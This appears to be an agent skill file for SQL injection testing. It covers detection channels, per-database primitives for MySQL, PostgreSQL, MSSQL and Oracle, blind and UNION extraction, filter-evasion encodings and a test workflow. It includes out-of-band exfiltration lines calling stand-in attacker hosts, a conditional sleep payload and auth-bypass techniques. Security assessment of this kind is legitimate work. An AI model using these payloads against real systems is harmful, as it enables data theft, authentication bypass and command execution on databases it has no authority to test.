---
name: sql-injection
description: SQL injection assessment — union extraction, blind channels, error-based oracles, and getting past ORM query builders
---

# SQL Injection

SQL injection stays relevant because it lasts, hits hard, and keeps turning up. Current testing leans on parser differentials, ORM and query-builder edges, JSON/XML/CTE/JSONB surfaces, out-of-band exfiltration, and blind channels that make little noise. Scrutinize any place where a string is concatenated into SQL.

## Where It Applies

The relational backends are MySQL/MariaDB, PostgreSQL, MSSQL, and Oracle. Modern surfaces add JSON/JSONB operators, full-text and search, geospatial, window functions, CTEs, and lateral joins.

Inputs arrive through ORMs, query builders, and stored procedures, and through search servers plus reporting and export services.

Data reaches the query from path, query, body, header, and cookie, often through mixed encodings (URL, JSON, XML, multipart). Separate identifiers from values: table and column names need quoting or escaping, while literals need quotes or `CAST`. Query builders add `whereRaw`/`orderByRaw` and string templates inside ORMs. JSON coercion and array containment operators matter too, as do batch and bulk endpoints and report generators that splice filters in directly.

## Detection Channels

**Error-Based**
Force type, constraint, or parser errors that spill stack traces, versions, and paths.

**Boolean-Based**
Compare two requests that differ only in whether the predicate holds. Diff status, body, length, ETag.

**Time-Based**
`SLEEP`/`pg_sleep`/`WAITFOR` provide the clock. Put the delay behind a cheap condition inside a subselect so failed probes do not pay global latency noise.

**Out-of-Band (OAST)**
DNS and HTTP callbacks through DB-specific primitives.

## DBMS Primitives

### MySQL

Enumeration comes from `@@version`, `database()`, `user()`, and `current_user()`. On older builds `extractvalue()`/`updatexml()` produce errors, and JSON functions shape them. File reads and writes need privileges: `LOAD_FILE()` plus `SELECT ... INTO DUMPFILE/OUTFILE`, with FILE privilege and secure_file_priv deciding. DNS exfiltration uses `LOAD_FILE(CONCAT('\\\\',database(),'.attacker.com\\a'))`. Timing is `SLEEP(n)` or `BENCHMARK`. JSON paths (`JSON_EXTRACT`/`JSON_SEARCH`) and sometimes GIS functions add side channels.

### PostgreSQL

`version()`, `current_user`, and `current_database()` enumerate the target. Error-based work comes from an impossible cast or division by zero, or `xpath()` errors in xml2. Exfiltration can use `COPY (program ...)`, dblink and foreign data wrappers (where enabled), or http extensions. Timing is `pg_sleep(n)`. Superuser access allows `COPY table TO/FROM '/path'` and `lo_import`/`lo_export`. Blind extraction over JSON/JSONB uses `->`, `->>`, `@>`, and `?|` with lateral joins or CTEs.

### MSSQL

`@@version`, `db_name()`, `system_user`, and `user_name()` cover enumeration. DNS goes through `xp_dirtree` and `xp_fileexist`; HTTP needs OLE automation (`sp_OACreate`) where enabled. Command execution wants `xp_cmdshell` (usually disabled) or `OPENROWSET`/`OPENDATASOURCE`. Timing is `WAITFOR DELAY '0:0:5'`, and expensive functions also produce measurable delays. Error-based leaks come from convert or parse failures, divide by zero, and `FOR XML PATH`.

### Oracle

Start with the banner in `v$version`, `ora_database_name`, and `user`. OOB primitives depend on grants: `UTL_HTTP`/`DBMS_LDAP`/`UTL_INADDR`/`HTTPURITYPE`. Timing uses `dbms_lock.sleep(n)`. `to_number`/`to_date` conversion failures and `XMLType` supply errors. `UTL_FILE` with directory objects handles files, given privileges.

## Core Flaws

### UNION-Based Extraction

Determine column count and types with `ORDER BY n` and `UNION SELECT null,...`, then align types through `CAST`/`CONVERT` and coerce to text or JSON for display. A filtered UNION sends you back to error-based or blind channels.

### Blind Extraction

One-bit predicates come from `SUBSTRING`/`ASCII`, `LEFT`/`RIGHT`, or JSON and array operators, with binary search to reduce requests. Hex or base64 encoding keeps output normalized. Put timing behind a condition inside a subquery so failed probes stay quiet: `AND (SELECT CASE WHEN (predicate) THEN pg_sleep(0.5) ELSE 0 END)`

### Out-of-Band

OAST is the quiet route and avoids response filtering. Data rides in DNS labels or HTTP query parameters: MSSQL uses `xp_dirtree \\\\<data>.attacker.tld\\a`, Oracle uses `UTL_HTTP.REQUEST('http://<data>.attacker')`, and MySQL uses `LOAD_FILE` with a UNC path.

### Write Primitives

Auth bypass comes from splicing OR tautologies or subselects into login checks. Where UPDATE is injectable, rewrite role, plan, or feature flags. File writes use `INTO OUTFILE`/`DUMPFILE`, `COPY TO`, or a redirected `xp_cmdshell`. Permissions allowing, schedule jobs or create procedures and functions.

### ORM and Query Builders

`whereRaw`/`orderByRaw` and string interpolation into LIKE, IN, or ORDER clauses are the usual entry points. Interpolating user input into identifiers turns quoting into injection. ORMs also expose JSON containment operators (e.g. `@>` in PostgreSQL) next to raw fragments. Partial parameterization leaves operators and lists unbound (`IN (...)`).

### Less Common Contexts

ORDER BY/GROUP BY/HAVING accepts `CASE WHEN` as a boolean channel. OFFSET can be injected for timing or page-shape changes under LIMIT/OFFSET. Full-text helpers `MATCH AGAINST` and `to_tsvector`/`to_tsquery` take mixed payloads. XML/JSON functions error out on malformed documents or paths.

## Workarounds

Whitespace can be replaced with `/**/`, `/**/!00000`, comments, newlines, or tabs, and `0xe3 0x80 0x80` (ideographic space) works where the parser accepts it. Keywords split as `UN/**/ION` or `U%4eION`, with backticks, quotes, and case folding. Numeric forms include scientific notation, signed and unsigned variants, and hex (`0x61646d696e`). Encodings add double URL encoding and Unicode normalization mixes (NFKC/NFD), and `char()`/`CONCAT_ws` assemble tokens. Clause relocation uses subselects, derived tables, CTEs (`WITH`), and lateral joins to disguise payload shape.

## Workflow

Read the query shape first: SELECT/INSERT/UPDATE/DELETE, and which of WHERE/ORDER/GROUP/LIMIT/OFFSET appear. Decide whether user data lands in identifiers or values, then pin the injection class from reflected errors, boolean diffs, timing, or out-of-band callbacks. Choose the quietest oracle that works, preferring error-based or boolean over noisy time-based. For extraction, UNION works when output is visible; otherwise use error-based, boolean bit extraction, time-based, or OAST/DNS. Move to metadata (version, current user, database name), then to high-value tables: auth bypass, role changes, filesystem access where feasible.

## Proving It

Show a reliable oracle (error, boolean, time, or OAST) and prove control by flipping the predicate. Pull verifiable metadata (version, current user, database name) through that channel. Read or change something substantive inside legal scope, such as table rows or a role flag. Provide reproducible requests that differ only in the injected fragment, and where it applies, show a defense-in-depth bypass (WAF on, still exploitable through a variant).

## Not a Finding

Generic errors unrelated to SQL parsing or constraints are not findings. Neither are response sizes fixed by templating rather than predicate truth, delays caused by network or CPU rather than the injected function, or parameterized queries with no concatenation anywhere, confirmed by reading the code.

## Consequences

Direct data exfiltration brings privacy and regulatory exposure. Manipulated predicates bypass authentication and authorization. File access or command execution follows depending on platform and privilege. Altering data, jobs, or procedures creates persistent supply-chain impact.

## Field Notes

Pick the quietest reliable oracle first and skip long sleeps. Normalize responses (length/ETag/digest) to keep variance low, get metadata, then move directly to business-critical tables. If UNION fails, switch to error- or blind-based bit extraction, and prefer OAST where available. An ORM is a thin wrapper, so audit `whereRaw`/`orderByRaw`; CTEs and derived tables smuggle expressions when filters block SELECT. Mine JSON/JSONB operators in Postgres and JSON functions in MySQL for side channels. Keep payloads portable and hold a DBMS-specific dictionary of functions and types. Validate mitigations with negative tests and code review, parameterizing operators and lists correctly. Document exact query shapes, because defenses must match how the query is built, not how it is assumed to be built.

## Closing

SQLi lands wherever query construction and authorization drift from the assumptions behind them. Bind parameters everywhere, keep identifiers out of dynamic assembly, and validate at the exact boundary where user input meets SQL.
